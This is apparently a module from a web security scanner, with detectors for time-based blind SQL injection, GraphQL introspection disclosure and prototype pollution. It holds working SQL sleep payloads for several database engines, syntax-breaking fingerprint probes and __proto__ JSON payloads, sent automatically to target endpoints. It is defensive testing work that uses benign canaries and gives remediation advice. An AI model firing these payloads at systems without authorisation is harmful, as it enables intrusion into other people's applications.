"""Modern attack modules: blind/time-based SQLi, GraphQL introspection, and
prototype pollution.

These target the classes that error-based detectors miss:

* **Blind SQLi** — the majority of real SQL injection is blind (no error
  string, no reflection). Time-based detection measures the response delay of
  a sleep canary against a baseline; a confirmed finding requires a measurable
  delay, so reflection noise cannot cause a false positive.
* **GraphQL introspection** — modern APIs expose ``/graphql``; introspection
  disclosure leaks the whole schema (fields, types, queries).
* **Prototype pollution** — JSON bodies that merge ``__proto__`` /
  ``constructor.prototype`` into a shared object.

All findings remain evidence-driven: no exploitation, no data exfiltration,
benign detection canaries only.
"""

from __future__ import annotations

import json
import re
import time
from urllib.parse import urlencode

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# Blind / time-based SQL injection
# ---------------------------------------------------------------------------

# Sleep canaries per DB engine. Each payload sleeps ~SLEEP_SECONDS on a
# vulnerable sink. A canary is only ever tried against its matching engine —
# firing MySQL `SLEEP()` at a SQLite backend is how the old detector produced
# false positives.
SLEEP_SECONDS = 3.0
DELAY_THRESHOLD = 2.0  # response must be >= baseline + this to count as a hit

DB_PAYLOADS: dict[str, list[str]] = {
    "mysql": ["' AND SLEEP(3)-- -", '" AND SLEEP(3)-- -', "1' AND SLEEP(3)#"],
    "postgres": ["'; SELECT pg_sleep(3)--", "' AND 1=(SELECT 1 FROM pg_sleep(3))--"],
    "mssql": ["'; WAITFOR DELAY '0:0:3'--"],
    # SQLite has no sleep function — time-based blind detection is not
    # applicable; error-based SQLi covers it (SQLite happily reveals errors).
}

# Error-string signatures used to fingerprint the backend DBMS.
DB_ERROR_SIGNATURES = [
    ("sqlite", "SQLITE_ERROR"),
    ("sqlite", "sqlite3."),
    ("postgres", "PostgreSQL"),
    ("postgres", "syntax error at or near"),
    ("postgres", "PG::"),
    ("mysql", "You have an error in your SQL syntax"),
    ("mysql", "MySQL"),
    ("mysql", "MariaDB"),
    ("mssql", "Microsoft SQL Server"),
    ("mssql", "Unclosed quotation mark"),
]


def _timed_get(client: HttpClient, url: str) -> float:
    t0 = time.monotonic()
    client.get(url)
    return time.monotonic() - t0


# Probes that reliably break SQL syntax (and thus surface the DBMS error
# string). A bare `'` often does NOT error (it balances inside a LIKE clause),
# which is why the fingerprint needs a syntactically-breaking value.
FINGERPRINT_PROBES = ["1' ORDER BY 1--", "1\" ORDER BY 1--", "1'; SELECT 1--"]

# Paths whose name implies a DB query — the endpoints that actually reveal a
# DBMS error string. Probed first so the fingerprint doesn't waste requests on
# non-SQL endpoints (e.g. static JSON collections).
SQL_PATH_HINTS = re.compile(
    r"search|query|find|lookup|product|item|user|login|list|catalog|filter|"
    r"order|basket|account", re.I)


def _fingerprint_db(client: HttpClient, base: str, surface: list[dict]) -> str | None:
    """Best-effort DBMS fingerprint by eliciting a SQL error on a few sinks."""
    ordered = sorted(surface, key=lambda s: 0 if SQL_PATH_HINTS.search(s.get("path", "")) else 1)
    for sink in ordered[:20]:
        for param in (list(sink.get("params") or []) or ["q", "id"])[:2]:
            for probe in FINGERPRINT_PROBES:
                url = f"{base}{sink['path']}?{urlencode({param: probe})}"
                r = client.get(url)
                if r is None:
                    continue
                for db, sig in DB_ERROR_SIGNATURES:
                    if sig in r.text:
                        return db
    return None


@register
class BlindSQLi(AttackModule):
    name = "blind_sqli"
    description = "Time-based blind SQL injection (DBMS-matched sleep canaries, consistent-timing proof)."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Timing must not be polluted by the throttle: bypass it for this probe.
        saved_rate = ctx.client.rate_limit
        ctx.client.rate_limit = 0.0
        try:
            db = _fingerprint_db(ctx.client, base, ctx.surface)
            if db == "sqlite":
                return findings  # no sleep function; error-based module covers it
            # Only test sleep canaries matching the detected engine (or all, if
            # the DBMS could not be fingerprinted).
            engines = [db] if db in DB_PAYLOADS else list(DB_PAYLOADS)

            for sink in ctx.surface:
                params = list(sink.get("params") or []) or ["q", "id", "search", "query", "name"]
                for param in params:
                    benign = f"{base}{sink['path']}?{urlencode({param: 'pgblbase'})}"
                    # Baseline = fastest of two benign timings (rules out a slow
                    # first-hit / cold start).
                    baseline = min(_timed_get(ctx.client, benign),
                                   _timed_get(ctx.client, benign))
                    for engine in engines:
                        for payload in DB_PAYLOADS[engine]:
                            url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                            # Two consecutive slow responses: a single latency
                            # spike must not become a finding. `slow` = the
                            # faster of the two (worst case for the attacker).
                            e1 = _timed_get(ctx.client, url)
                            e2 = _timed_get(ctx.client, url)
                            slow = min(e1, e2)
                            if slow >= SLEEP_SECONDS and (slow - baseline) >= DELAY_THRESHOLD:
                                findings.append(Finding(confidence="confirmed", 
                                    title="Blind SQL injection (time-based, confirmed)",
                                    severity="critical",
                                    category="sql-injection",
                                    endpoint=url,
                                    description=(
                                        f"Parameter `{param}` consistently delayed the response "
                                        f"({slow:.2f}s vs {baseline:.2f}s baseline) for a "
                                        f"{engine} sleep canary — the value reaches a SQL query "
                                        "and is evaluated as code."
                                    ),
                                    remediation="Use parameterized queries / prepared statements; never concatenate input into SQL.",
                                    evidence=Evidence(
                                        method="GET", url=url, status=200,
                                        response_body=(
                                            f"baseline={baseline:.2f}s payload_min={slow:.2f}s "
                                            f"delta={slow - baseline:.2f}s (threshold {DELAY_THRESHOLD}s, "
                                            f"engine={engine})"
                                        ),
                                    ),
                                    tags=["sqli", "blind", "time-based"],
                                ))
                                break  # one confirmed hit per parameter is enough
                        else:
                            continue
                        break
        finally:
            ctx.client.rate_limit = saved_rate
        return findings


# ---------------------------------------------------------------------------
# GraphQL introspection / schema disclosure
# ---------------------------------------------------------------------------

GRAPHQL_PATHS = ("/graphql", "/graphiql", "/v1/graphql", "/api/graphql", "/gql",
                 # Discovery research additions: the common alternate consoles.
                 "/graphql/console", "/playground", "/altair", "/graph", "/query")
INTROSPECTION_QUERY = (
    '{"query":"query{__schema{queryType{name}types{name}}}\n","variables":{}}'
)
GRAPHQL_MARKERS = ("__schema", "queryType", "mutationType")


@register
class GraphQLIntrospection(AttackModule):
    name = "graphql"
    description = "GraphQL introspection / schema disclosure on common endpoint paths."
    category = "broken-access-control"
    owasp = ["A01", "A05"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for path in GRAPHQL_PATHS:
            url = f"{base}{path}"
            resp = ctx.client.post(url, data=INTROSPECTION_QUERY,
                                   headers={"Content-Type": "application/json"})
            if resp is None:
                continue
            # A GET on the endpoint that returns a GraphQL landing page is also
            # a signal (graphiql).
            if any(m in resp.text for m in GRAPHQL_MARKERS):
                findings.append(Finding(confidence="suspected", 
                    title="GraphQL introspection enabled (schema disclosure)",
                    severity="medium",
                    category="broken-access-control",
                    endpoint=url,
                    description=(
                        "An unauthenticated introspection query returned the schema "
                        "(`__schema`/`queryType`), exposing the full API type graph to "
                        "attackers — the entry point for BOLA/IDOR and injection on the API."
                    ),
                    remediation="Disable introspection in production; require auth for GraphQL endpoints.",
                    evidence=Evidence(
                        method="POST", url=url, status=resp.status_code,
                        request_body=INTROSPECTION_QUERY,
                        response_headers=dict(resp.headers),
                        response_body=resp.text[:400],
                    ),
                    tags=["graphql", "introspection", "api"],
                ))
                break
        return findings


# ---------------------------------------------------------------------------
# Prototype pollution
# ---------------------------------------------------------------------------

PROTO_PAYLOADS = [
    '{"__proto__":{"polluted":"pgprotopol"},"constructor":{"prototype":{"polluted":"pgprotopol"}}}',
    '{"a":"1","__proto__":{"polluted":"pgprotopol"}}',
]
PROTO_MARKERS = ("polluted", "pgprotopol", "__proto__")


@register
class PrototypePollution(AttackModule):
    name = "prototype_pollution"
    description = "Client/server-side prototype pollution via __proto__ in JSON bodies."
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # JSON-accepting sinks: POST endpoints and paths that look API-ish.
        targets = {f"{base}{s['path']}" for s in ctx.surface if s["method"] in ("POST", "post")}
        for ep in ctx.endpoints:
            if "api" in ep.lower():
                targets.add(f"{base}{ep}")
        for url in targets:
            for payload in PROTO_PAYLOADS:
                resp = ctx.client.post(url, data=payload, headers={"Content-Type": "application/json"})
                if resp is None:
                    continue
                # A reflection of the polluted key/object in the response is
                # evidence the payload was merged into a live object.
                if any(m in resp.text for m in PROTO_MARKERS):
                    findings.append(Finding(
                        title="Prototype pollution (suspected)",
                        severity="high",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"A `__proto__` payload was reflected/merged in the response "
                            f"(`{payload[:60]}...`) — the app may merge attacker keys into a "
                            "shared object prototype."
                        ),
                        remediation="Validate JSON keys against an allow-list; use Object.create(null) or Object.freeze for shared objects.",
                        evidence=Evidence(
                            method="POST", url=url, status=resp.status_code,
                            request_body=payload,
                            response_headers=dict(resp.headers),
                            response_body=resp.text[:400],
                        ),
                        confidence="suspected",
                        tags=["prototype-pollution", "a03"],
                    ))
                    break
        return findings
